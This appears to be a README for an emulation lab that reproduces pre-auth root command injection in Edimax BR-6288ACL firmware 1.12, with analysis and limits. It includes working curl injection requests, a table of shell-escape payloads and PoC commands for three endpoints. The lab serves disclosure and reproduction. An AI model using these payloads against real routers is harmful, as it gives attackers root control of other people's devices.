# CVE-2026-145768 — EDIMAX BR-6288ACL v1.12: pre-auth RCE via `tftpsIP`

An unauthenticated POST to `/goform/formAutoFWupgrade` runs arbitrary commands
as **root** on the router. Affects firmware **1.12**; I found no later release
for this model to compare against, so this is "1.12 is vulnerable", not "fixed
in X". Analysis in [`report/CVE-2026-145768.md`](report/CVE-2026-145768.md).

This lab emulates the **real vendor firmware**: `bin/webs` in the container is
the byte-for-byte `bOA 0.94.14rc21` MIPS-I big-endian binary out of the
official 1.12 image, running under `qemu-user`, with `system()` children
executing the firmware's own MIPS `/bin/sh`.

## The bug in one paragraph

`tftpsIP` is read with `websGetVar` and handed to an unescaped `sprintf`, then
to `system()`:

```c
sprintf(buf, "cd /tmp; tftp -g -r %s %s", zipfile, tftpsIP);
system(buf);
```

Nothing escapes it, and the request is dispatched before any auth check. It is
executed **twice** per request: the code repeats the same `sprintf` + `system`
with `md5file` in front.

## The one thing that makes a naive PoC fail: `action` must be `vpn`

The handler dispatches on a `strcmp` chain over the `action` parameter, and
`tftpsIP` is only read in the branch taken when `action == "vpn"`
(`0x00450bf4` `strcmp(action,"vpn")`, `0x00450bfc` `bnez v0, 0x451810` falls
through into the tftp block).

The device's own `auto_upgrade.asp` posts `action=download_FW`, which takes the
`getfw.sh` + `/bin/reboot.sh 30 &` path and **never reaches the sink**. Copy the
value out of the ASP page and you will conclude the bug is not there — I did,
before re-reading the disassembly.

## Quick start

```bash
sha256sum -c yixuan-edimax-br6288acl-112.tar.sha256
docker load -i yixuan-edimax-br6288acl-112.tar

# mode A (high fidelity, recommended): system() runs the firmware MIPS /bin/sh
docker run -itd --privileged --name br6288 -p 127.0.0.1:8090:80 \
       yixuan/edimax-br6288acl:1.12

docker logs -f br6288      # wait for "webs listening on :80"
```

Then, from the host:

```bash
python3 poc-cve-2026-145768.py --target http://127.0.0.1:8090 \
        --expect vulnerable --timeout 40 \
        --readback 'docker exec br6288 cat /fw/var/pwn.txt' \
        --readback-want 'uid=0'
```

```
  kind     check                                          observed                 expected       verdict
  -------------------------------------------------------------------------------------------------------
  control  GET / (webs alive)                             yes                      yes            OK
  control  POST benign tftpsIP=127.0.0.1                  HTTP 200                 HTTP 200       OK
  exploit  POST tftpsIP='127.0.0.1;<cmd>;'                HTTP 200 in 23.5s        HTTP 200, ran  OK
  control  same endpoint, no Authorization header at all  HTTP 200                 HTTP 200       OK
  exploit  readback contains 'uid=0'                      uid=0(root) gid=0(root)  uid=0          OK
REPRO_VERDICT: PASS tftpsIP reaches system() unescaped and ran the injected command
```

By hand, three requests, no credentials:

```bash
# benign control - proves HTTP 200 alone is not the finding
curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' \
     -d 'action=vpn&tftpsIP=127.0.0.1&zipfile=a.zip&md5file=aa' \
     http://127.0.0.1:8090/goform/formAutoFWupgrade

# injection
curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' \
     --data-urlencode 'action=vpn' \
     --data-urlencode 'tftpsIP=127.0.0.1;id > /tmp/pwn.txt;' \
     --data-urlencode 'zipfile=a.zip' --data-urlencode 'md5file=aa' \
     http://127.0.0.1:8090/goform/formAutoFWupgrade

docker exec br6288 cat /fw/var/pwn.txt     # uid=0(root) gid=0(root)
```

`--noproxy '*'` is required on this host: a global proxy hijacks loopback ports.

### It takes ~23 seconds, and that is the firmware

The handler runs `tftp -g -r <zipfile> <tftpsIP>` **before** the injected
command, and tftp blocks until it times out when nothing answers on 69/udp.
Three escape styles all work; `$(...)` runs before the tftp call, so it is
fastest:

| payload | runs |
|---|---|
| `127.0.0.1;id>/tmp/x;` | after the tftp timeout |
| `127.0.0.1$(id>/tmp/x)` | before the tftp call |
| `127.0.0.1;(id>/tmp/x)&` | immediately, backgrounded |

Keep the trailing `;`, otherwise the rest of the `sprintf` template is appended
to your command as an argument.

## Emulation facts worth knowing before you re-test

| | |
|---|---|
| Web server | **Boa 0.94.14rc21** (`bin/webs`), MIPS-I **big-endian** — `qemu-mipsel` is the wrong interpreter |
| Web root | `/web`, `DocumentRoot /web`, `DirectoryIndex index1.asp` |
| `/tmp` | a **symlink to `/var`** — `/tmp/pwn.txt` inside is `rootfs/var/pwn.txt` outside |
| Flash | faked as `/dev/mtdblock0` (4 MiB) with the vendor `etc/config.bin` at `0x6000`. Without it `apmib_init()` fails and **webs dies after one request** |
| Auth | `boa.conf` has `Auth / /etc/boa/boa.passwd`, but `/goform/*` is dispatched before it is consulted |

The flash row is the one that will waste your afternoon: the symptom is "every
HTTP request kills the server", which looks exactly like a broken PoC. It is
not — `auth_authorize` dereferences a NULL that `apmib_get` returns once
`apmib_init` has failed.

### Two run modes

| | mode A `--privileged` | mode B (unprivileged) |
|---|---|---|
| binfmt_misc registered | yes (by the entrypoint) | no |
| `system()`'s `/bin/sh` | firmware native MIPS busybox | x86 static busybox |
| `webs` itself | native MIPS | native MIPS |
| Injection works | yes | yes |

Mode A registers a kernel-global binfmt entry and removes it again on
`docker stop`. If you `docker rm -f` instead, clean up with:

```bash
docker run --rm --privileged debian:bookworm bash -c \
  'mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc && \
   echo -1 > /proc/sys/fs/binfmt_misc/qemu-mips'
```

The entrypoint prints which mode it picked; the downgrade is never silent.

## Four more reported endpoints: two are real, two are not

[`report/four-more-cves.md`](report/four-more-cves.md) covers the other four
CVEs reported against this firmware. Measured:

| CVE | endpoint | parameter | verdict |
|---|---|---|---|
| CVE-2026-145767 | `/goform/formAccept` | `submit-url` | **RCE as root** |
| CVE-2026-145769 | `/goform/formWlanMP` | `e2pTxFreqOffset` | **RCE as root** |
| CVE-2026-145770 | `/goform/formWlbasic` | `repeaterSSID` | not executable |
| CVE-2026-145771 | `/goform/formWlbasic5G` | `repeaterSSID` | not executable |

```bash
docker exec br6288 sh -c 'rm -f /fw/var/poc_*.txt'
python3 poc-edimax-4cves.py --target http://127.0.0.1:8090 \
        --readback 'docker exec br6288 cat /fw/var/%s' \
        --expect 145767,145769
```

Two details that break naive PoCs:

- **`formAccept` takes no prefix.** `submit-url` is passed to `system()`
  directly, with no format string, so the whole value must be the command.
  `submit-url=;id>/tmp/x;` is a shell syntax error; use
  `submit-url=id>/tmp/x`.
- **`formWlbasic` only stores `repeaterSSID` when `apMode` is 6 or 2.** Without
  that field the block is skipped and the test proves nothing.

`repeaterSSID` does reach `apmib_set(0x1be)` unvalidated — that part is real —
but nothing in the firmware evals it. `$REPEATER_SSID` is never assigned
anywhere; the one place that reads it (`saveiq.sh:17`) does
``eval `flash get REPEATER_SSID` ``, which the shell treats as an *assignment*
with the payload inside single quotes. Three loading variants were measured;
none executes. Calling 770/771 RCE would be wrong.

## What this lab does NOT show

- **No real hardware.** qemu-user executes the vendor binaries, but the
  kernel, MTD and wireless driver are simulated. Anything that depends on the
  real kernel is untested.
- **No fixed firmware.** No later release for this model was found or tested.
- **No memory-corruption exploit.** The 68-byte `websGetVar` result does feed a
  fixed stack buffer and a long value crashes the process, but no
  return-address control was developed. The RCE claim rests on command
  injection, which needs no corruption.
- **`zipfile` not exercised.** It reaches the same `sprintf`; `tftpsIP` alone
  suffices, so it was not tested separately.
- **The other ~350 `/goform/*` handlers were not audited.** Only the five named
  CVEs were examined.
- **Only `e2pTxFreqOffset` of the 30 ATE parameters was tested.** All thirty
  share one unescaped `sprintf` + `system`, so the other twenty-nine are very
  likely live too, but they were not sent individually.

## Image

`yixuan/edimax-br6288acl:1.12` — 1 container, the vendor SquashFS tree under
`/fw` plus a static `qemu-mips`. Built from the official `BR6288ACL_1.12.zip`
(zip SHA-256 `fbcd343a…`); unpacking record in
[`docker/EXTRACT.md`](docker/EXTRACT.md).

| | |
|---|---|
| Port | **80** in the container (`--port 80` for `verify-image.sh`) |
| Landing page | `/` → 302 → `/index1.asp` → 200 |
| Server header | `Boa/0.94.14rc21` |
| Firmware version | `/etc/version` → `1.12` |
| Default admin password | unknown — `boa.passwd` holds an unsalted-MD5 crypt hash that did not match a common-password list. **Not needed**: the vulnerable handler requires no credentials at all. |

## Warning

This container serves firmware with an unauthenticated root RCE and no admin
password set. Bind it to loopback as above. Never expose it to an untrusted
network.

## Layout

```
README.md                            this file
DELIVERY.md                          what ships, what was measured
poc-cve-2026-145768.py               tftpsIP reproducer, --expect vulnerable|fixed
poc-edimax-4cves.py                  the other four CVEs; --expect 145767,145769
report/CVE-2026-145768.md            binary analysis, addresses, limits
report/four-more-cves.md             the other four: 2 real, 2 not
captures/CVE-2026-145768.pcap        62 frames: benign / injected / no-auth
captures/poc-run-vulnerable.txt      PoC stdout for the passing run
captures/CVE-2026-145767.pcap        32 frames: POST formAccept + controls
captures/CVE-2026-145769.pcap        22 frames: POST formWlanMP
captures/CVE-2026-145770.pcap        12 frames: POST formWlbasic (no exec)
captures/CVE-2026-145771.pcap        14 frames: POST formWlbasic5G (no exec)
captures/CVE-2026-145767-145771.pcap 90 frames, the unsplit original
captures/captures.sha256             sha256 of all of the above
captures/poc-4cves-run.txt           PoC stdout for those
docker/Dockerfile                    two-stage qemu-user emulation image
docker/entrypoint.sh                 fake flash + binfmt + supervisor
docker/EXTRACT.md                    unpacking record and key addresses
docker/rootfs/                       vendor SquashFS tree, unmodified
docker/BR6288ACL_1.12.zip            original vendor package
```
